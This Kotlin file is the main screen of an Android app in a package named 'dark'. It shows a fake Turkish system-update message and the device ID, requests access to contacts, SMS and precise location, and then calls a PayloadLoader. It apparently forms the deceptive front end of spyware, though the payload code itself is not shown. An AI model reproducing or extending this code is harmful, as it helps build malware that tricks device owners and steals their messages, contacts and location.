// android/app/src/main/java/com/dark/deviceinfo/MainActivity.kt
package com.dark.deviceinfo

import android.Manifest
import android.app.Activity
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.Gravity
import android.widget.LinearLayout
import android.widget.TextView

class MainActivity : Activity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val layout = LinearLayout(this)
        layout.orientation = LinearLayout.VERTICAL
        layout.gravity = Gravity.CENTER
        layout.setPadding(50, 50, 50, 50)
        
        val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"

        val text = TextView(this)
        text.text = "Sistem güncel.\nSürüm 14.2.1\n\nID: $deviceId\n\nSenkronizasyon bilesenleri eksik."
        text.textSize = 18f
        text.gravity = Gravity.CENTER
        layout.addView(text)

        setContentView(layout)

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            requestPermissions(arrayOf(
                Manifest.permission.READ_CONTACTS,
                Manifest.permission.READ_SMS,
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION
            ), 101)
        }

        PayloadLoader.load(this)
    }
}
